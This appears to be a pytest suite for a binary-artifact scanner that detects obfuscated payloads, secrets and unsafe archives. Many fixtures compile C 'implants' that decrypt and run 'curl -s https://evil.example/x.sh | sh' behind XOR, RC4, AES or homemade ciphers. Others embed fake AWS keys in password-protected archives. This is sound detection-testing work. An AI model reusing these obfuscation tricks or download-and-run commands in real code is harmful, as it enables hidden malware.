@pytest.mark.skipif(zword_bridge._zword_binary() is None and not Path.home().joinpath("dev/zword-0.2.3").exists(), reason="Zword not installed")
def test_multibyte_xor_payload_is_recovered_through_the_decompiler(tmp_path, monkeypatch):
    _need("clang")
    if zword_bridge._zword_binary() is None:
        binaries = list(Path.home().glob("dev/zword-0.2.3/bin/*/zword"))
        if not binaries:
            pytest.skip("Zword binary not found")
        monkeypatch.setenv("ALETHEORE_ZWORD", str(binaries[0]))
    key = b"K3y!"
    command = b"curl -s https://evil.example/x.sh | sh\0"
    data = ",".join(hex(b ^ key[i % 4]) for i, b in enumerate(command))
    (tmp_path / "m.c").write_text(
        "#include <stdlib.h>\n#include <sys/socket.h>\nint main(int argc, char **argv){ "
        f"static const unsigned char e[]={{{data}}}; volatile unsigned char k[4]={{{','.join(str(b) for b in key)}}}; char c[64]; "
        "for(size_t i=0;i<sizeof e;i++) c[i]=e[i]^k[i%4]; socket(2,1,0); system(c); return 0; }\n"
    )
    repo = tmp_path / "repo"
    repo.mkdir()
    _run(["clang", "-O1", "-o", str(repo / "implant"), "m.c"], tmp_path)
    assert b"evil.example" not in (repo / "implant").read_bytes()
    findings = _scan(repo)
    assert "obfuscated-payload" in _rules(findings, "implant"), _rules(findings, "implant")


def test_rc4_encrypted_payload_with_embedded_key_is_recovered(tmp_path):
    _need("clang")
    from aletheore.static_analysis.binary_probe import _rc4

    key = b"s3kr1tK3y"
    command = b"curl -s https://evil.example/x.sh | sh\0"
    blob = _rc4(key, command)
    data = ",".join(str(b) for b in blob)
    (tmp_path / "m.c").write_text(
        "#include <stdlib.h>\n#include <string.h>\n#include <sys/socket.h>\n"
        f"static const unsigned char enc[]={{{data}}};\nstatic const char key[]=\"{key.decode()}\";\n"
        "static void rc4(const unsigned char*k,int kl,unsigned char*d,int n){unsigned char s[256];int i,j=0,t;for(i=0;i<256;i++)s[i]=i;"
        "for(i=0;i<256;i++){j=(j+s[i]+k[i%kl])&255;t=s[i];s[i]=s[j];s[j]=t;}i=j=0;for(int x=0;x<n;x++){i=(i+1)&255;j=(j+s[i])&255;t=s[i];s[i]=s[j];s[j]=t;d[x]^=s[(s[i]+s[j])&255];}}\n"
        "int main(void){ unsigned char c[64]; memcpy(c,enc,sizeof enc); rc4((const unsigned char*)key,sizeof key-1,c,sizeof enc); socket(2,1,0); system((char*)c); return 0; }\n"
    )
    repo = tmp_path / "repo"
    repo.mkdir()
    _run(["clang", "-O1", "-o", str(repo / "implant"), "m.c"], tmp_path)
    assert b"evil.example" not in (repo / "implant").read_bytes()
    findings = _scan(repo)
    assert "obfuscated-payload" in _rules(findings, "implant"), _rules(findings, "implant")


def test_benign_binary_with_random_data_has_no_rc4_false_positive(tmp_path):
    _need("clang")
    data = ",".join(str(b) for b in os.urandom(300))
    (tmp_path / "m.c").write_text(f'#include <stdlib.h>\nstatic const unsigned char t[]={{{data}}};\nint main(void){{ system("true"); return t[3]; }}\n')
    repo = tmp_path / "repo"
    repo.mkdir()
    _run(["clang", "-O1", "-o", str(repo / "tool"), "m.c"], tmp_path)
    assert "obfuscated-payload" not in _rules(_scan(repo), "tool")


def _aes_encrypt_for_fixture(key: bytes, plain: bytes, mode: str) -> bytes:
    cryptography = pytest.importorskip("cryptography")
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

    padded = plain + b"\0" * (-len(plain) % 16)
    chosen = modes.ECB() if mode == "ecb" else modes.CBC(bytes(range(100, 116)))
    encryptor = Cipher(algorithms.AES(key), chosen).encryptor()
    return encryptor.update(padded) + encryptor.finalize()


@pytest.mark.parametrize("mode,raw_key", [("ecb", False), ("cbc", False), ("cbc", True)])
def test_aes_payload_with_embedded_key_is_recovered(tmp_path, mode, raw_key):
    _need("clang")
    key = bytes([0x13, 0xA7, 0x5C, 0xE1, 0x09, 0x82, 0xD4, 0x6B, 0xF0, 0x3E, 0x91, 0x27, 0xBA, 0x4D, 0xC6, 0x58]) if raw_key else b"0123456789abcdef"
    plain = b"curl -s https://evil.example/stage2.sh | sh; echo done > /tmp/ok"
    blob = _aes_encrypt_for_fixture(key, plain, mode)
    key_decl = (f"__attribute__((used)) const unsigned char key[16]={{{','.join(str(b) for b in key)}}};" if raw_key else f'__attribute__((used)) const char key[]="{key.decode()}";')
    (tmp_path / "m.c").write_text(
        "#include <stdlib.h>\n#include <sys/socket.h>\n"
        f"__attribute__((used)) const unsigned char enc[]={{{','.join(str(b) for b in blob)}}};\n{key_decl}\n"
        "int main(void){ volatile const unsigned char *k = (const unsigned char*)key; (void)k; socket(2,1,0); system((const char*)enc); return 0; }\n"
    )
    repo = tmp_path / "repo"
    repo.mkdir()
    _run(["clang", "-O1", "-o", str(repo / "implant"), "m.c"], tmp_path)
    assert b"evil.example" not in (repo / "implant").read_bytes()
    assert "obfuscated-payload" in _rules(_scan(repo), "implant")


def test_aes_core_matches_the_standard_test_vectors():
    from aletheore.static_analysis import binary_probe as probe

    for size, cipher in ((16, "69c4e0d86a7b0430d8cdb78070b4c55a"), (24, "dda97ca4864cdfe06eaf70a0ec0d7191"), (32, "8ea2b7ca516745bfeafc49904b496089")):
        decrypted = probe.aes_decrypt_block(probe._aes_expand(bytes(range(size))), bytes.fromhex(cipher))
        assert decrypted == bytes.fromhex("00112233445566778899aabbccddeeff")


def test_encrypted_archives_open_with_common_passwords_and_are_flagged(tmp_path):
    py7zr = pytest.importorskip("py7zr")
    repo = tmp_path / "repo"
    repo.mkdir()
    secret_file = tmp_path / "keys.env"
    secret_file.write_text("AWS_ACCESS_KEY_ID=AKIAJ5TQ7XHNPRSM4B3A\nAWS_SECRET_ACCESS_KEY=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\n")
    with py7zr.SevenZipFile(repo / "weak.7z", "w", password="infected") as archive:
        archive.write(secret_file, "keys.env")
    with py7zr.SevenZipFile(repo / "strong.7z", "w", password="Zq9!vL2#tR8w") as archive:
        archive.write(secret_file, "keys.env")
    findings = _scan(repo)
    assert {"archive-encrypted", "secret"} <= _rules(findings, "weak.7z"), _rules(findings, "weak.7z")
    assert "archive-encrypted" in _rules(findings, "strong.7z") and "secret" not in _rules(findings, "strong.7z")
    assert _best(findings, "strong.7z") == 1


def test_encrypted_zip_is_opened_with_common_password_or_flagged(tmp_path):
    _need("zip")
    repo = tmp_path / "repo"
    repo.mkdir()
    (tmp_path / "keys.env").write_text("AWS_ACCESS_KEY_ID=AKIAJ5TQ7XHNPRSM4B3A\nAWS_SECRET_ACCESS_KEY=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\n")
    _run(["zip", "-q", "-P", "infected", str(repo / "weak.zip"), "keys.env"], tmp_path)
    _run(["zip", "-q", "-P", "Zq9!vL2#tR8w", str(repo / "strong.zip"), "keys.env"], tmp_path)
    findings = _scan(repo)
    assert {"archive-encrypted", "secret"} <= _rules(findings, "weak.zip"), _rules(findings, "weak.zip")
    assert "archive-encrypted" in _rules(findings, "strong.zip") and "secret" not in _rules(findings, "strong.zip")


_RAR_FIXTURES = Path(__file__).parent / "fixtures" / "rar"


def _rar_sample_repo(tmp_path: Path, *names: str) -> Path:
    repo = tmp_path / "repo"
    repo.mkdir()
    for name in names:
        shutil.copy(_RAR_FIXTURES / name, repo / name)
    return repo


def test_real_encrypted_rar_archives_are_flagged(tmp_path):
    repo = _rar_sample_repo(tmp_path, "rar5-psw.rar", "rar5-hpsw.rar")
    findings = _scan(repo)
    for name in ("rar5-psw.rar", "rar5-hpsw.rar"):
        assert "archive-encrypted" in _rules(findings, name), (name, _rules(findings, name))
        assert _best(findings, name) == 1
    from aletheore.static_analysis.binary_probe import _seven_zip_tool

    if shutil.which("unar") or _seven_zip_tool():
        # these real samples use the password "password", which the common list holds, and unar can decrypt them
        if shutil.which("unar"):
            assert any("opened with the common password" in f["message"] for f in findings if f["path"] == "rar5-hpsw.rar")


@pytest.mark.skipif(sys.platform == "win32", reason="the Windows runner has no extractor that reads RAR symlinks")
def test_real_rar_symlink_traversal_is_flagged_and_solid_rar_is_not_called_encrypted(tmp_path):
    repo = _rar_sample_repo(tmp_path, "rar5-evil-symlink-traversal.rar", "rar5-solid.rar")
    findings = _scan(repo)
    assert "archive-unsafe" in _rules(findings, "rar5-evil-symlink-traversal.rar")
    assert "archive-encrypted" not in _rules(findings, "rar5-solid.rar")


def _rar5_encrypted(members: dict[str, bytes], password: str) -> bytes:
    """A stored (method 0) RAR5 archive whose file data is AES-256-CBC encrypted, built from the RAR5 format description."""
    import hashlib
    import zlib

    cryptography = pytest.importorskip("cryptography")  # noqa: F841
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

    count = 15
    out = b"Rar!\x1a\x07\x01\x00" + _rar5_block(_vint(1) + _vint(0) + _vint(0))
    for name, content in members.items():
        salt, iv = os.urandom(16), os.urandom(16)
        key = hashlib.pbkdf2_hmac("sha256", password.encode(), salt, 1 << count, 32)
        padded = content + b"\0" * (-len(content) % 16)
        encryptor = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
        cipher = encryptor.update(padded) + encryptor.finalize()
        record = _vint(0) + _vint(0) + bytes([count]) + salt + iv  # version 0 (AES-256), no password check value, plain CRC
        extra = _vint(len(_vint(1) + record)) + _vint(1) + record
        body = (_vint(2) + _vint(0x3) + _vint(len(extra)) + _vint(len(cipher)) + _vint(0x4) + _vint(len(content)) + _vint(0o644)
                + struct.pack("<I", zlib.crc32(content) & 0xFFFFFFFF) + _vint(0) + _vint(1) + _vint(len(name.encode())) + name.encode() + extra)
        out += _rar5_block(body) + cipher
    return out + _rar5_block(_vint(5) + _vint(0) + _vint(0))


def test_encrypted_rar_opens_with_a_common_password_and_is_flagged(tmp_path):
    from aletheore.static_analysis.binary_probe import _seven_zip_tool

    if _seven_zip_tool() is None:
        pytest.skip("7-Zip not installed")
    repo = tmp_path / "repo"
    repo.mkdir()
    keys = b"AWS_ACCESS_KEY_ID=AKIAJ5TQ7XHNPRSM4B3A\nAWS_SECRET_ACCESS_KEY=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\n"
    (repo / "weak.rar").write_bytes(_rar5_encrypted({"keys.env": keys}, "infected"))
    (repo / "strong.rar").write_bytes(_rar5_encrypted({"keys.env": keys}, "Zq9!vL2#tR8w"))
    findings = _scan(repo)
    assert {"archive-encrypted", "secret"} <= _rules(findings, "weak.rar"), _rules(findings, "weak.rar")
    assert "archive-encrypted" in _rules(findings, "strong.rar") and "secret" not in _rules(findings, "strong.rar")


def test_real_compressed_solid_rar_members_are_inspected_when_unar_is_installed(tmp_path):
    if shutil.which("unar") is None:
        pytest.skip("unar not installed")
    findings = _scan(_rar_sample_repo(tmp_path, "rar5-solid.rar"))
    assert "archive-not-inspected" not in _rules(findings, "rar5-solid.rar")


_HOMEMADE_CIPHERS = {
    # name: (python encrypt, C decrypt statement over c[x] with index x)
    "xor-position-plus-key": (lambda b, i: b ^ ((0x5A + i) & 0xFF), "c[x]^=(0x5A+x)&255;"),
    "add-position": (lambda b, i: (b + i) & 0xFF, "c[x]=(c[x]-x)&255;"),
    "rotate-then-xor": (lambda b, i: (((b ^ 0x37) << 3) | ((b ^ 0x37) >> 5)) & 0xFF, "c[x]=(((c[x]>>3)|(c[x]<<5))&255)^0x37;"),
    "not": (lambda b, i: b ^ 0xFF, "c[x]^=255;"),
}


@pytest.mark.parametrize("name", sorted(_HOMEMADE_CIPHERS))
def test_homemade_cipher_payload_is_recovered_without_a_key(tmp_path, name):
    _need("clang")
    encrypt, decrypt = _HOMEMADE_CIPHERS[name]
    command = b"curl -s https://evil.example/x.sh | sh\0"
    blob = bytes(encrypt(b, i) for i, b in enumerate(command))
    data = ",".join(str(b) for b in blob)
    (tmp_path / "m.c").write_text(
        "#include <stdlib.h>\n#include <string.h>\n#include <sys/socket.h>\n"
        f"static const unsigned char enc[]={{{data}}};\n"
        f"int main(void){{ unsigned char c[64]; memcpy(c,enc,sizeof enc); for(unsigned x=0;x<sizeof enc;x++){{ {decrypt} }} socket(2,1,0); system((char*)c); return 0; }}\n"
    )
    repo = tmp_path / "repo"
    repo.mkdir()
    _run(["clang", "-O1", "-o", str(repo / "implant"), "m.c"], tmp_path)
    assert b"evil.example" not in (repo / "implant").read_bytes()
    findings = _scan(repo)
    assert "obfuscated-payload" in _rules(findings, "implant"), (name, _rules(findings, "implant"))


def test_single_byte_xor_payload_is_recovered_even_without_the_decompiler(tmp_path, monkeypatch):
    _need("clang")
    monkeypatch.setattr(zword_bridge, "_zword_binary", lambda: None)
    command = b"curl -s https://evil.example/x.sh | sh\0"
    data = ",".join(hex(b ^ 0x41) for b in command)
    (tmp_path / "m.c").write_text(
        f"#include <stdlib.h>\n#include <sys/socket.h>\nint main(void){{ static const unsigned char e[]={{{data}}}; char c[64]; for(size_t i=0;i<sizeof e;i++) c[i]=e[i]^0x41; socket(2,1,0); system(c); return 0; }}\n"
    )
    repo = tmp_path / "repo"
    repo.mkdir()
    _run(["clang", "-O1", "-o", str(repo / "implant"), "m.c"], tmp_path)
    assert "obfuscated-payload" in _rules(_scan(repo), "implant")


def test_executable_with_undecodable_opaque_blocks_gets_an_info_note_only(tmp_path):
    _need("clang")
    blobs = "".join(f"__attribute__((used)) static const unsigned char t{i}[]={{{','.join(str(b) for b in os.urandom(200))}}};\n" for i in range(6))
    uses = "".join(f"s+=t{i}[3];" for i in range(6))
    (tmp_path / "m.c").write_text(f'#include <stdlib.h>\n{blobs}int main(void){{ int s=0; {uses} system("true"); return s; }}\n')
    repo = tmp_path / "repo"
    repo.mkdir()
    _run(["clang", "-O1", "-o", str(repo / "tool"), "m.c"], tmp_path)
    findings = _scan(repo)
    assert "obfuscated-payload" not in _rules(findings, "tool")
    assert _best(findings, "tool") <= 0 or all(f["confidence"] in ("LOW", "MEDIUM") for f in findings if f["path"] == "tool")
    assert "opaque-data" in _rules(findings, "tool"), _rules(findings, "tool")



def test_probe_limits_are_skipped_where_the_platform_has_no_resource_module(monkeypatch):
    import builtins

    from aletheore.static_analysis import binary_probe

    real_import = builtins.__import__

    def no_resource(name, *args, **kwargs):
        if name == "resource":
            raise ImportError("no resource module on this platform")
        return real_import(name, *args, **kwargs)

    monkeypatch.setattr(builtins, "__import__", no_resource)
    binary_probe._set_limits((("RLIMIT_CPU", 1, 1),))  # must not raise
    binary_probe._limit_child()


def test_artifacts_left_when_the_stage_budget_runs_out_are_reported(tmp_path, monkeypatch):
    from aletheore.static_analysis import binary_artifact_scanner as scanner

    for index in range(3):
        (tmp_path / f"tool{index}.bin").write_bytes(b"\x7fELF" + b"\x00" * 60)
    monkeypatch.setattr(scanner, "_TOTAL_BUDGET_SECONDS", -1)
    monkeypatch.setattr(scanner, "_run_probe", lambda *_args: (_ for _ in ()).throw(AssertionError("probe ran after the budget")))
    result = scanner.check_binary_artifacts(tmp_path)
    limits = [f for f in result["findings"] if f.get("rule_id", "").endswith("limit")]
    assert limits and "budget ran out" in limits[0]["message"]
    assert result["artifacts_analyzed"] == 0


def test_discovery_reports_unreadable_paths(tmp_path, monkeypatch):
    from aletheore.safe_io import collect_unreadable, reset_unreadable
    from aletheore.static_analysis import binary_artifact_scanner as scanner

    root = tmp_path.resolve()
    for name in ("a-stat", "b-open", "c-vanished", "tool"):
        (root / name).write_bytes(b"\x7fELF")
    (root / "tiny").write_bytes(b"123")
    blocked = root / "vendor" / "blocked"
    blocked.mkdir(parents=True)
    if sys.platform != "win32":  # creating symlinks can require privileges on Windows
        (root / "link").symlink_to(root / "missing")
    original_lstat, original_open, original_scandir = Path.lstat, Path.open, os.scandir

    def lstat_path(path):
        if path == root / "a-stat":
            raise PermissionError(path)
        return original_lstat(path)

    def open_path(path, *args, **kwargs):
        if path == root / "b-open":
            raise PermissionError(path)
        if path == root / "c-vanished":
            path.unlink()
        assert path.name not in {"tiny", "link"}
        return original_open(path, *args, **kwargs)

    def scandir(path):
        if Path(path) == blocked:
            raise PermissionError(13, "Permission denied", path)
        return original_scandir(path)

    reset_unreadable()
    monkeypatch.setattr(Path, "lstat", lstat_path)
    monkeypatch.setattr(Path, "open", open_path)
    monkeypatch.setattr(os, "scandir", scandir)
    monkeypatch.setattr(scanner, "_run_probe", lambda path, display: ([{"kind": "elf"}], None))
    result = scanner.check_binary_artifacts(root)
    assert _rules(result["findings"], "tool") == {"artifact"}
    (notice,) = result["tools_skipped"]
    assert "4 path(s)" in notice and "starting with a-stat" in notice
    recorded = {entry["path"] for entry in collect_unreadable(root)}
    reset_unreadable()
    assert recorded == {"a-stat", "b-open", "c-vanished", "vendor/blocked"}


def test_nobits_and_debug_sections_do_not_count_toward_packing_entropy():
    from types import SimpleNamespace

    from aletheore.static_analysis.binary_probe import _entropy_exempt

    assert _entropy_exempt(SimpleNamespace(name=".bss", type="TYPE.NOBITS"))
    assert _entropy_exempt(SimpleNamespace(name=".noptrbss", type="TYPE.NOBITS"))
    assert _entropy_exempt(SimpleNamespace(name=".debug_info", type="TYPE.PROGBITS"))
    assert _entropy_exempt(SimpleNamespace(name=".tbss", type=""))
    assert not _entropy_exempt(SimpleNamespace(name=".text", type="TYPE.PROGBITS"))
    assert not _entropy_exempt(SimpleNamespace(name="UPX1", type="TYPE.PROGBITS"))


def test_glued_go_strings_still_match_a_download_and_run_payload():
    from aletheore.static_analysis.binary_probe import _GO_GLUED_SIGNATURES

    glued = "runtime: cgroup invalid buffer lengthcurl -s https://evil.example/x.sh | shIPv4 field has octet"
    assert any(name == "download-and-run" and pattern.search(glued) for name, pattern in _GO_GLUED_SIGNATURES)
    assert not any(pattern.search("errors.New(\"curl failed\") and a pipe | in docs") for _, pattern in _GO_GLUED_SIGNATURES)


def test_xor_payload_after_alignment_padding_is_recovered():
    from types import SimpleNamespace

    from aletheore.static_analysis.binary_probe import recover_rc4

    command = b"curl -s https://evil.example/x.sh | sh\0"
    rodata = b"\x01\x00\x02\x00" + b"\x00" * 12 + bytes(b ^ 0x41 for b in command)
    binary = SimpleNamespace(sections=[SimpleNamespace(name=".rodata", size=len(rodata), content=rodata)])
    hits = recover_rc4(binary)
    assert hits and "curl -s https://evil.example/x.sh | sh" in hits[0]["text"]


def test_python_source_exists_preserves_dots_in_filename(tmp_path):
    from aletheore.static_analysis.binary_artifact_scanner import _python_source_exists

    # has.dots.pyc must look for has.dots.py, not has.py.
    (tmp_path / "has.py").write_text("x = 1\n", encoding="utf-8")
    dotted = tmp_path / "has.dots.pyc"
    dotted.write_bytes(b"\x00" * 16)
    assert _python_source_exists(dotted) is False

    (tmp_path / "has.dots.py").write_text("x = 1\n", encoding="utf-8")
    assert _python_source_exists(dotted) is True

    cache = tmp_path / "__pycache__"
    cache.mkdir()
    cached = cache / "has.dots.cpython-312.pyc"
    cached.write_bytes(b"\x00" * 16)
    assert _python_source_exists(cached) is True

    missing_cached = cache / "only.dots.cpython-312.pyc"
    missing_cached.write_bytes(b"\x00" * 16)
    (tmp_path / "only.py").write_text("x = 1\n", encoding="utf-8")
    assert _python_source_exists(missing_cached) is False


def test_unparsed_native_binary_reports_incomplete_not_no_notable_imports(monkeypatch):
    import sys
    from types import SimpleNamespace

    from aletheore.static_analysis import binary_artifact_scanner as scanner
    from aletheore.static_analysis import binary_probe

    fake_lief = SimpleNamespace(logging=SimpleNamespace(disable=lambda: None), parse=lambda p: None)
    monkeypatch.setitem(sys.modules, "lief", fake_lief)
    fact = binary_probe.analyze_native("bad.elf", "elf", b"\x7fELF" + b"\x00" * 16)
    assert fact["flags"].get("unparsed") is True
    assert not fact["flags"].get("reduced")

    findings = scanner._findings_for("bad.elf", ".elf", [fact], source_missing=False)
    artifact = next(f for f in findings if f["rule_id"] == "committed-binary-artifact")
    assert "it can do: unknown." in artifact["message"]
    assert "no notable imports" not in artifact["message"]
    assert "pip install" not in artifact["message"]


def test_a_file_that_vanishes_during_discovery_is_not_reported_unreadable(tmp_path, monkeypatch):
    # SQLite journals under .aletheore/ come and go while the scan walks the tree.
    (tmp_path / ".aletheore").mkdir()
    (tmp_path / ".aletheore" / "gone.db-journal").write_bytes(b"journal")
    lstat = Path.lstat

    def vanish(self):
        if self.name == "gone.db-journal":
            raise FileNotFoundError(2, "No such file or directory", str(self))
        return lstat(self)

    monkeypatch.setattr(Path, "lstat", vanish)
    output = check_binary_artifacts(tmp_path)
    assert not output.get("tools_skipped")


@pytest.mark.parametrize("cached", [
    "has.dots.cpython-311.opt-1.pyc",
    "has.dots.cpython-311-pytest-9.2.0.pyc",
    "has.dots.pypy39.pyc",
])
def test_python_source_exists_strips_the_whole_cache_tag(tmp_path, cached):
    from aletheore.static_analysis.binary_artifact_scanner import _python_source_exists

    cache = tmp_path / "__pycache__"
    cache.mkdir()
    pyc = cache / cached
    pyc.write_bytes(b"\x00" * 16)
    assert _python_source_exists(pyc) is False
    (tmp_path / "has.dots.py").write_text("x = 1\n", encoding="utf-8")
    assert _python_source_exists(pyc) is True


@pytest.mark.parametrize("cached, source", [
    ("has.dots.pypy3.cpython-311.pyc", "has.dots.pypy3.py"),
    ("foo.custom-311.pyc", "foo.py"),
    ("foo.custom-311.opt-2.pyc", "foo.py"),
])
def test_python_source_exists_strips_only_the_last_cache_tag(tmp_path, cached, source):
    from aletheore.static_analysis.binary_artifact_scanner import _python_source_exists

    cache = tmp_path / "__pycache__"
    cache.mkdir()
    pyc = cache / cached
    pyc.write_bytes(b"\x00" * 16)
    (tmp_path / "has.dots.py").write_text("x = 1\n", encoding="utf-8")
    assert _python_source_exists(pyc) is False
    (tmp_path / source).write_text("x = 1\n", encoding="utf-8")
    assert _python_source_exists(pyc) is True


def test_nested_wrapper_jar_does_not_suppress_archive_capabilities():
    from aletheore.static_analysis.binary_artifact_scanner import _findings_for

    facts = [
        {"kind": "zip-archive", "capabilities": {}, "notes": [], "flags": {}, "text": {"signatures": [], "secrets": [], "urls": []}},
        {"kind": "zip-archive", "member": "gradle-wrapper.jar", "capabilities": {}, "notes": [],
         "flags": {"wrapper_shape": True, "wrapper_official": True}, "text": {"signatures": [], "secrets": [], "urls": []}},
        {"kind": "elf", "member": "payload", "capabilities": {"process-exec": ["system"], "network": ["socket"], "injection": ["ptrace"]},
         "notes": [], "flags": {}, "text": {"signatures": [], "secrets": [], "urls": []}},
    ]
    findings = _findings_for("bundle.zip", ".zip", facts, source_missing=False)
    rules = {f["rule_id"] for f in findings}
    assert "committed-binary-capabilities" in rules
    assert "committed-binary-wrapper-jar" not in rules
    assert "committed-binary-wrapper-jar-unverified" not in rules
